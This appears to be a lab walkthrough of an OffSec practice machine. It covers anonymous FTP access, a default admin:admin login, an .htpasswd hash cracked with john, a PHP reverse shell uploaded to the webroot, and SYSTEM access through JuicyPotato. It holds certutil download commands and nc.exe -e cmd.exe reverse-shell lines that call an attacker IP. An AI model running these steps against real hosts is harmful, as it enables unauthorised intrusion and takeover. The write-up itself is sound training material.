## Initial Foothold

Port scan `192.168.197.46`
```
PORT     STATE SERVICE        VERSION
21/tcp   open  ftp            zFTPServer 6.0 build 2011-10-17
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| total 9680
| ----------   1 root     root      5610496 Oct 18  2011 zFTPServer.exe
| ----------   1 root     root           25 Feb 10  2011 UninstallService.bat
| ----------   1 root     root      4284928 Oct 18  2011 Uninstall.exe
| ----------   1 root     root           17 Aug 13  2011 StopService.bat
| ----------   1 root     root           18 Aug 13  2011 StartService.bat
| ----------   1 root     root         8736 Nov 09  2011 Settings.ini
| dr-xr-xr-x   1 root     root          512 Dec 15 23:12 log
| ----------   1 root     root         2275 Aug 09  2011 LICENSE.htm
| ----------   1 root     root           23 Feb 10  2011 InstallService.bat
| dr-xr-xr-x   1 root     root          512 Nov 08  2011 extensions
| dr-xr-xr-x   1 root     root          512 Nov 08  2011 certificates
|_dr-xr-xr-x   1 root     root          512 Jul 17 03:52 accounts
242/tcp  open  direct?
3145/tcp open  csi-lfap?
| fingerprint-strings: 
|   NULL, mydoom: 
|_    220 .
3389/tcp open  ms-wbt-server?
|_ssl-date: 2026-12-15T15:15:05+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=LIVDA
| Issuer: commonName=LIVDA
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha1WithRSAEncryption
| Not valid before: 2026-07-15T19:52:47
| Not valid after:  2027-01-14T19:52:47
| MD5:     bcd7 e822 8179 65eb 0254 bdaa d3a4 7f8c
| SHA-1:   eef2 c653 c083 56b1 ac43 f25f c75c 7817 f8de 047d
|_SHA-256: 14db 13a6 5108 553a 7301 1d5f 8e0d 169b 84cc b1f4 5c1c cbfa ca14 6afc b5d8 44e3
| rdp-ntlm-info: 
|   Target_Name: LIVDA
|   NetBIOS_Domain_Name: LIVDA
|   NetBIOS_Computer_Name: LIVDA
|   DNS_Domain_Name: LIVDA
|   DNS_Computer_Name: LIVDA
|   Product_Version: 6.0.6001
|_  System_Time: 2026-12-15T15:15:00+00:00

```
Ports
- 21 (ftp) - Can login anonymously.
```
┌──(kali㉿kali)-[~/offsec/authby]
└─$ ftp anonymous@192.168.197.46 
Connected to 192.168.197.46.
220 zFTPServer v6.0, build 2011-10-17 14:25 ready.
331 User name received, need password.
Password: 
230 User logged in, proceed.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls
229 Entering Extended Passive Mode (|||2049|)
150 Opening connection for /bin/ls.
total 9680
----------   1 root     root      5610496 Oct 18  2011 zFTPServer.exe
----------   1 root     root           25 Feb 10  2011 UninstallService.bat
----------   1 root     root      4284928 Oct 18  2011 Uninstall.exe
----------   1 root     root           17 Aug 13  2011 StopService.bat
----------   1 root     root           18 Aug 13  2011 StartService.bat
----------   1 root     root         8736 Nov 09  2011 Settings.ini
dr-xr-xr-x   1 root     root          512 Dec 15 23:12 log
----------   1 root     root         2275 Aug 09  2011 LICENSE.htm
----------   1 root     root           23 Feb 10  2011 InstallService.bat
dr-xr-xr-x   1 root     root          512 Nov 08  2011 extensions
dr-xr-xr-x   1 root     root          512 Nov 08  2011 certificates
dr-xr-xr-x   1 root     root          512 Jul 17 03:52 accounts
226 Closing data connection.
ftp> 
```

One exploit I found on exploitdb: zFTPServer Suite 6.0.0.52 - 'rmdir' Directory Traversal 
https://www.exploit-db.com/exploits/18235

Went to get files but the files are empty.
```
┌──(kali㉿kali)-[~/offsec/authby/ftp]
└─$ wget -r ftp://Anonymous:pass@192.168.197.46
```

Enumerate ftp abit.
```
ftp> cd certificates
250 CWD Command successful.
ftp> ls
229 Entering Extended Passive Mode (|||2050|)
150 Opening connection for /bin/ls.
total 0
226 Closing data connection.
ftp> cd ../
250 CWD Command successful.
ftp> ls
229 Entering Extended Passive Mode (|||2051|)
150 Opening connection for /bin/ls.
total 9680
----------   1 root     root      5610496 Oct 18  2011 zFTPServer.exe
----------   1 root     root           25 Feb 10  2011 UninstallService.bat
----------   1 root     root      4284928 Oct 18  2011 Uninstall.exe
----------   1 root     root           17 Aug 13  2011 StopService.bat
----------   1 root     root           18 Aug 13  2011 StartService.bat
----------   1 root     root         8736 Nov 09  2011 Settings.ini
dr-xr-xr-x   1 root     root          512 Dec 15 23:12 log
----------   1 root     root         2275 Aug 09  2011 LICENSE.htm
----------   1 root     root           23 Feb 10  2011 InstallService.bat
dr-xr-xr-x   1 root     root          512 Nov 08  2011 extensions
dr-xr-xr-x   1 root     root          512 Nov 08  2011 certificates
dr-xr-xr-x   1 root     root          512 Jul 17 03:52 accounts
226 Closing data connection.
ftp> cd accounts
250 CWD Command successful.
ftp> ls
229 Entering Extended Passive Mode (|||2052|)
150 Opening connection for /bin/ls.
total 4
dr-xr-xr-x   1 root     root          512 Jul 17 03:52 backup
----------   1 root     root          764 Jul 17 03:52 acc[Offsec].uac
----------   1 root     root         1032 Dec 15 23:15 acc[anonymous].uac
----------   1 root     root          926 Jul 17 03:52 acc[admin].uac
226 Closing data connection.
ftp> 
```

Two users, offsec and admin. We can try `admin:admin` and `offsec:offsec` against ftp. We managed to login to admin.
```
┌──(kali㉿kali)-[~/offsec/authby/ftp]
└─$ ftp admin@192.168.197.46                                                             
Connected to 192.168.197.46.
220 zFTPServer v6.0, build 2011-10-17 14:25 ready.
331 User name received, need password.
Password: admin
230 User logged in, proceed.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls
229 Entering Extended Passive Mode (|||2096|)
150 Opening connection for /bin/ls.
total 3
-r--r--r--   1 root     root           76 Nov 08  2011 index.php
-r--r--r--   1 root     root           45 Nov 08  2011 .htpasswd
-r--r--r--   1 root     root          161 Nov 08  2011 .htaccess
226 Closing data connection.
ftp> mget *
mget index.php [anpqy?]? y
229 Entering Extended Passive Mode (|||2099|)
150 File status okay; about to open data connection.
100% |***************************************************************************************************************|    76        1.24 MiB/s    00:00 ETA
226 Closing data connection.
76 bytes received in 00:00 (1.47 KiB/s)
mget .htpasswd [anpqy?]? y
229 Entering Extended Passive Mode (|||2100|)
150 File status okay; about to open data connection.
100% |***************************************************************************************************************|    45      601.99 KiB/s    00:00 ETA
226 Closing data connection.
45 bytes received in 00:00 (0.87 KiB/s)
mget .htaccess [anpqy?]? y
229 Entering Extended Passive Mode (|||2101|)
150 File status okay; about to open data connection.
100% |***************************************************************************************************************|   161        3.13 MiB/s    00:00 ETA
226 Closing data connection.
161 bytes received in 00:00 (3.04 KiB/s)
ftp> exit
221 Goodbye.
```

Under .htpasswd, we get
```
offsec:$apr1$oRfRsc/K$UpYpplHDlaemqseM39Ugg0
```

We crack with john and got `offsec:elite`
```
┌──(kali㉿kali)-[~/offsec/authby/ftp]
└─$ john -w=/usr/share/wordlists/rockyou.txt .htpasswd   
Warning: detected hash type "md5crypt", but the string is also recognized as "md5crypt-long"
Use the "--format=md5crypt-long" option to force loading these as that type instead
Using default input encoding: UTF-8
Loaded 1 password hash (md5crypt, crypt(3) $1$ (and variants) [MD5 256/256 AVX2 8x3])
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
elite            (offsec)     
1g 0:00:00:00 DONE (2026-12-15 10:48) 7.142g/s 181028p/s 181028c/s 181028C/s 191192..260989
Use the "--show" option to display all of the cracked passwords reliably
Session completed. 
```
Creds cannot login to ftp or rdp.

- 242 (web) - its a webpage asking for creds. We try `offsec:elite` and logged in.
```
﻿Qui e nuce nuculeum esse volt, frangit nucem!
```
We downloaded index.php just now from admin ftp login. And it has these exact words. Maybe this is the webroot and if we upload a reverse php shell there, we can get a foothold.

We took the php ivan from revshells.com and uploaded it.
```
┌──(kali㉿kali)-[~/offsec/authby/ftp]
└─$ nano php-rev.php                                                                
┌──(kali㉿kali)-[~/offsec/authby/ftp]
└─$ ftp admin@192.168.197.46
Connected to 192.168.197.46.
220 zFTPServer v6.0, build 2011-10-17 14:25 ready.
331 User name received, need password.
Password: 
230 User logged in, proceed.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> put php-rev.php
local: php-rev.php remote: php-rev.php
229 Entering Extended Passive Mode (|||2102|)
150 File status okay; about to open data connection.
100% |***************************************************************************************************************|  9292       55.73 MiB/s    00:00 ETA
226 Closing data connection.
9292 bytes sent in 00:00 (166.12 KiB/s)
ftp> 
```

Go to firefox `http://192.168.197.46:242/php-rev.php` and obtain a rev shell on penelope port 242.
## Privesc

```
C:\wamp\bin\apache\Apache2.2.21>whoami /all

USER INFORMATION
----------------

User Name    SID                                          
============ =============================================
livda\apache S-1-5-21-1204100616-2260006253-652133421-1000


GROUP INFORMATION
-----------------

Group Name                           Type             SID          Attributes                                        
==================================== ================ ============ ==================================================
Everyone                             Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                        Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\SERVICE                 Well-known group S-1-5-6      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users     Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization       Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
LOCAL                                Well-known group S-1-2-0      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication     Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\High Mandatory Level Unknown SID type S-1-16-12288 Mandatory group, Enabled by default, Enabled group


PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State   
============================= ========================================= ========
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled 
SeImpersonatePrivilege        Impersonate a client after authentication Enabled 
SeCreateGlobalPrivilege       Create global objects                     Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
```

We have SeImpersonatePrivilege so its GodPotato4 time. Nevermind its GodPotato2 since machine net framework is v2.
```
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\NET Framework Setup\NDP"
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\NET Framework Setup\NDP\v2.0.50727
```

```
certutil -urlcache -f http://192.168.45.247/GodPotato-NET2.exe Godpotato.exe
certutil -urlcache -f http://192.168.45.247/nc.exe nc.exe
```

```
Godpotato.exe -cmd "cmd /c C:\Users\apache\Desktop\nc.exe 192.168.45.247 3145 -e cmd.exe"
```

No combase module found. For boxes this old, lets try **JuicyPotato**. We need the x86 which is 32bits.
```
C:\Users\apache\Desktop>systeminfo

Host Name:                 LIVDA
OS Name:                   Microsoftr Windows Serverr 2008 Standard 
OS Version:                6.0.6001 Service Pack 1 Build 6001
OS Manufacturer:           Microsoft Corporation
OS Configuration:          Standalone Server
OS Build Type:             Multiprocessor Free
Registered Owner:          Windows User
Registered Organization:   
Product ID:                92573-OEM-7502905-27565
Original Install Date:     12/19/2009, 11:25:57 AM
System Boot Time:          12/15/2026, 7:08:45 AM
System Manufacturer:       VMware, Inc.
System Model:              VMware Virtual Platform
System Type:               X86-based PC
Processor(s):              1 Processor(s) Installed.
                           [01]: x64 Family 25 Model 1 Stepping 1 AuthenticAMD ~2650 Mhz
BIOS Version:              Phoenix Technologies LTD 6.00, 11/12/2020
Windows Directory:         C:\Windows
System Directory:          C:\Windows\system32
Boot Device:               \Device\HarddiskVolume1
System Locale:             en-us;English (United States)
Input Locale:              en-us;English (United States)
Time Zone:                 (GMT-08:00) Pacific Time (US & Canada)
Total Physical Memory:     2,047 MB
Available Physical Memory: 1,655 MB
Page File: Max Size:       1,985 MB
Page File: Available:      1,540 MB
Page File: In Use:         445 MB
Page File Location(s):     N/A
Domain:                    WORKGROUP
Logon Server:              N/A
Hotfix(s):                 N/A
Network Card(s):           N/A
```


 Juicy potato runs like this with an optional CLSID. However if we run with the default, it won't work on this machine.
```
certutil -urlcache -f http://192.168.45.247/Juicy.Potato.x86 JuicyPotato.exe

.\JuicyPotato.exe -l 1360 -p c:\windows\system32\cmd.exe -a "/c whoami" -t * -c <CLSID HERE>
```

We try out other CLSID and got a hit.
```
JuicyPotato.exe -l 8888 -p c:\windows\system32\cmd.exe -a "/c c:\users\apache\Desktop\nc.exe -e cmd.exe 192.168.45.247 3145" -t * -c {9B1F122C-2982-4e91-AA8B-E071D54F2A4D}
```

Caught shell at penelope port 3145
```
C:\Windows\system32>whoami
whoami
nt authority\system
```